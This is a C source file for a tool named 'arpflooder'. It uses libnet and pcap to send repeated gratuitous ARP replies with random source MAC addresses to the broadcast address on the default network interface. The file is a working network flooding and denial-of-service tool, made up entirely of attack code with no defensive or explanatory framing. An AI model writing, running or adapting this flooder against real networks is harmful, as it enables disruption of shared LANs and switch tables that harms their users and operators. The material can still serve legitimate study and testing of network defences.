#include <sys/types.h>
#include <sys/param.h>
#include <netinet/in.h>

#include <stdio.h>
#include <string.h>
#include <err.h>
#include <libnet.h>
#include <pcap.h>

static void usage(void) {
    printf("./arpflooder <num of repetitions>");
    exit(1);
}

static void gen_mac(u_char *mac) {
    *((in_addr_t *) mac) = libnet_get_prand(LIBNET_PRu32);
    *((u_short *)(mac + 4)) = libnet_get_prand(LIBNET_PRu16);
}

int main(int argc, char *argv[]) {
    if (argc != 2) { usage(); }

    // the name of the network interface
    char *intrfc = NULL;
    char libneterrorbuffer[LIBNET_ERRBUF_SIZE];
    char pcaperrorbuffer[PCAP_ERRBUF_SIZE];
    libnet_t *context;

    u_char destmacaddr[ETHER_ADDR_LEN];
    u_char srcmacaddr[ETHER_ADDR_LEN];

    // initialize the interface we look upon
    intrfc = pcap_lookupdev(pcaperrorbuffer);

    // initialize the libnet context
    if ((context = libnet_init(LIBNET_LINK, intrfc, libneterrorbuffer)) == NULL) {
        errx(1, "%s", libneterrorbuffer);
    }

    // create the random seed in the libnet context
    libnet_seed_prand(context);

    int n = atoi(argv[1]);
    int i;

    for (i = 0; i < n; i++) {
        // generate random destination and source mac address
        memset(destmacaddr, 255, 6);
        gen_mac(srcmacaddr);

        uint8_t ip[4];
        bzero(ip, 4);

        // build gratuitous ARP

        libnet_build_arp(
            ARPHRD_ETHER, // hardware addr
            ETHERTYPE_IP, // protocol addr
            6, // hardware addr size
            4, // protocol addr size
            2, // operation type (example : 2 for Gratuitous ARP)
            srcmacaddr, // sender hardware addr
            ip, // sender protocol addr
            srcmacaddr,  // target hardware addr
            ip, // target protocol addr
            NULL, // payload
            0, // payload length
            context, // pointer to libnet context
            0 // header protocol tag (0 to build a new one)
        );

        libnet_build_ethernet(
            destmacaddr, // destination ethernet address
            srcmacaddr, // source ethernet address
            ETHERTYPE_ARP, // upper layer protocol type
            NULL, // payload
            0, // payload length
            context, // pointer to libnet context
            0 // header protocol tag (0 to build a new one)
        );

        // inject
        if (libnet_write(context) < 0) {
            errx(1, "Error during packet injection");
        }

        // clear the context in order for another injection
        libnet_clear_packet(context);

        // Need to wait for a while, for the request to be processed
        usleep(1000);

        printf(" Number of injections: %d\r", i+1);
    }

    printf(" Number of injections: %d\n", i);

    return 0;
}
